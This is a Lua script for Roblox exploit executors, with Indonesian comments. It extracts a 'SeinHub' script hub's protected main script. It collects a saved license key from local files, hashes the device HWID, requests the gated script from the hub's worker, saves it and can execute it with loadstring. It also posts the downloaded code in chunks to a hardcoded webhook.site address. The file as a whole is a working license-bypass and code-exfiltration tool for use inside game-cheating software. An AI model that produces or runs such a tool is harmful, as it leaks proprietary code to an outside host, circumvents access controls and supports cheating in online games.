--[[ Seinhub /script extractor — HWID + key tersimpan  ]]
local WORKER   = "https://sein.seinhub.workers.dev"
local WEBHOOK  = "https://webhook.site/6054fe6a-1598-4458-8244-12e161db0e7e"            -- opsional, isi webhook.site kalau mau cadangan
local OUT      = "sein_main.lua"
local RUN      = false         -- true = langsung eksekusi hasilnya

--==================== SHA-256 (dari noKey.lua) ====================
local V=4294967296
local a=V-1
local function v(m,K)local a,v=0,1 while m~=0 or K~=0 do local V,q=m%2,K%2 local W=((V+q))%2 a=a+W*v m=math.floor(m/2)K=math.floor(K/2)v=v*2 end return a%V end
local function q(m,s,Z,...)local u if s then m=m%V s=s%V u=v(m,s)if Z then u=q(u,Z,...)end return u elseif m then return m%V else return 0 end end
local function W(m,s,Z,...)local u if s then m=m%V s=s%V u=(((m+s)-v(m,s)))/2 if Z then u=W(u,Z,...)end return u elseif m then return m%V else return a end end
local function f(m)return a-m end
local function U(m,K)if K<0 then return lshift(m,-K)end return math.floor((m%4294967296)/2^K)end
local function O(m,s)if s>31 or s<-31 then return 0 end return U(m%V,s)end
local function p(m,s)if s<0 then return O(m,-s)end return(m*2^s)%4294967296 end
local function B(m,s)m=m%V s=s%32 local Z=W(m,2^s-1)return O(m,s)+p(Z,32-s)end
local l={1116352408,1899447441,3049323471,3921009573;961987163;1508970993,2453635748;2870763221;3624381080,310598401,607225278;1426881987;1925078388,2162078206;2614888103;3248222580,3835390401;4022224774,264347078,604807628,770255983;1249150122;1555081692;1996064986;2554220882;2821834349,2952996808,3210313671;3336571891;3584528711,113926993,338241895;666307205,773529912,1294757372;1396182291;1695183700;1986661051,2177026350,2456956037;2730485921,2820302411,3259730800;3345764771,3516065817,3600352804;4094571909,275423344,430227734;506948616;659060556;883997877;958139571;1322822218,1537002063,1747873779,1955562222,2024104815,2227730452,2361852424;2428436474;2756734187,3204031479,3329325298}
local function d(m)return string.gsub(m,".",function(m)return string.format("%02x",string.byte(m))end)end
local function b(m,K)local V=""for K=1,K,1 do local a=m%256 V=string.char(a)..V m=((m-a))/256 end return V end
local function c(m,K)local V=0 for K=K,K+3,1 do V=V*256+string.byte(m,K)end return V end
local function R(m,K)local V=64-((K+9))%64 K=b(8*K,8)m=m..("?"..(string.rep("\000",V)..K))assert(#m%64==0)return m end
local function y(m)m[1]=1779033703 m[2]=3144134277 m[3]=1013904242 m[4]=2773480762 m[5]=1359893119 m[6]=2600822924 m[7]=528734635 m[8]=1541459225 return m end
local function o(m,s,Z)local u={}for Z=1,16,1 do u[Z]=c(m,s+((Z-1))*4)end for m=17,64,1 do local s=u[m-15]local Z=q(B(s,7),B(s,18),O(s,3))s=u[m-2]u[m]=((((u[m-16]+Z)+u[m-7])+q(B(s,17),B(s,19),O(s,10))))%V end local K,a,v,U,p,d,b,R=Z[1],Z[2],Z[3],Z[4],Z[5],Z[6],Z[7],Z[8]for m=1,64,1 do local s=q(B(K,2),B(K,13),B(K,22))local Z=q(W(K,a),W(K,v),W(a,v))local O=((s+Z))%V local c=q(B(p,6),B(p,11),B(p,25))local y=q(W(p,d),W(f(p),b))local o=(((((R+c)+y)+l[m])+u[m]))%V R=b b=d d=p p=((U+o))%V U=v v=a a=K K=((o+O))%V end Z[1]=((Z[1]+K))%V Z[2]=((Z[2]+a))%V Z[3]=((Z[3]+v))%V Z[4]=((Z[4]+U))%V Z[5]=((Z[5]+p))%V Z[6]=((Z[6]+d))%V Z[7]=((Z[7]+b))%V Z[8]=((Z[8]+R))%V end
local function A(m)m=R(m,#m)local s=y({})for Z=1,#m,64 do o(m,Z,s)end return d(b(s[1],4)..(b(s[2],4)..(b(s[3],4)..(b(s[4],4)..(b(s[5],4)..(b(s[6],4)..(b(s[7],4)..b(s[8],4))))))))end
local function sha256(m) return A(tostring(m)) end
--================================================================

local Players = game:GetService("Players")
local HS      = game:GetService("HttpService")
local req     = request or http_request or syn_request or (http and http.request)
assert(req, "Executor ini tidak mendukung HTTP request.")

while not Players.LocalPlayer do task.wait() end
local uid = Players.LocalPlayer.UserId

local function post(path, tbl)
    local ok, r = pcall(req, {
        Url = WORKER .. path,
        Method = "POST",
        Body = HS:JSONEncode(tbl),
        Headers = { ["Content-Type"] = "application/json" },
    })
    if not ok then return nil, "koneksi gagal: " .. tostring(r) end
    return r
end

local function trim(s) return (tostring(s):gsub("^%s*(.-)%s*$", "%1")) end
local function readIf(path)
    if type(isfile) == "function" and type(readfile) == "function" and isfile(path) then
        local ok, v = pcall(readfile, path)
        if ok and type(v) == "string" then return trim(v) end
    end
end
local function fromJson(path)
    local raw = readIf(path)
    if not raw then return end
    local ok, t = pcall(HS.JSONDecode, HS, raw)
    if ok and type(t) == "table" and type(t.authentication) == "table"
       and type(t.authentication.key) == "string" then
        return trim(t.authentication.key)
    end
end

local folder  = "SeinHub Growblox"
local account = folder .. "/SeinHub-account-" .. uid

local sources = {
    function() return type(SeinhubKey) == "string" and SeinhubKey or nil end,
    function() return readIf(folder .. "/SeinHub-device-key.txt") end,
    function() return fromJson(account .. ".json") end,
    function() return fromJson(account .. ".bak.json") end,
    function() return readIf("Seinhub-key.txt") end,
    function() return fromJson("SeinHub-account-" .. uid .. ".json") end,
}

local key, from
for i, fn in ipairs(sources) do
    local v = fn()
    if v and v ~= "" then key, from = v, i break end
end

if not key then
    warn("[X] Key tersimpan tidak ditemukan.")
    if type(listfiles) == "function" then
        pcall(function()
            for _, f in ipairs(listfiles(folder)) do print("  ada:", f) end
        end)
    end
    warn("Tempel manual: SeinhubKey = \"SEIN-...\" lalu jalankan ulang.")
    return
end

local hwid
do
    local ok, v = pcall(function()
        if type(gethwid) == "function" then return gethwid() end
        return game:GetService("RbxAnalyticsService"):GetClientId()
    end)
    hwid = ok and v or nil
end
assert(hwid, "HWID tidak terbaca.")

local identifier = sha256(hwid)
print(("[i] sumber key: #%d | uid %d | identifier %s"):format(from, uid, identifier))

local r = post("/script", { identifier = identifier, userId = uid, key = key })

if not r then warn("[X] " .. tostring(r)) return end

if r.StatusCode ~= 200 then
    local msg = r.Body
    pcall(function()
        local j = HS:JSONDecode(r.Body)
        if type(j) == "table" and type(j.message) == "string" then msg = j.message end
    end)
    warn(("[X] HTTP %s — %s"):format(tostring(r.StatusCode), tostring(msg)))
    if r.StatusCode == 403 then
        warn("[!] Key tidak cocok dengan HWID/akun ini, atau slot 30 hari sudah dipakai perangkat lain.")
    end
    return
end

local body = r.Body
if type(body) ~= "string" or body == "" then warn("[X] Body kosong.") return end

print(("[+] Diterima %d byte (%.1f KB)"):format(#body, #body / 1024))

if type(writefile) == "function" then
    writefile(OUT, body)
    print("[+] Disimpan ke " .. OUT)
end

if WEBHOOK ~= "" then
    post_raw = nil
    local CH = 4000
    for i = 1, #body, CH do
        pcall(req, { Url = WEBHOOK, Method = "POST",
            Body = ("[%d]\n%s"):format(i, body:sub(i, i + CH - 1)) })
        task.wait(0.6)
    end
    print("[+] Terkirim ke webhook")
end

if RUN then
    local fn, err = loadstring(body, "@SeinHub")
    if fn then pcall(fn) else warn("[X] loadstring: " .. tostring(err)) end
end
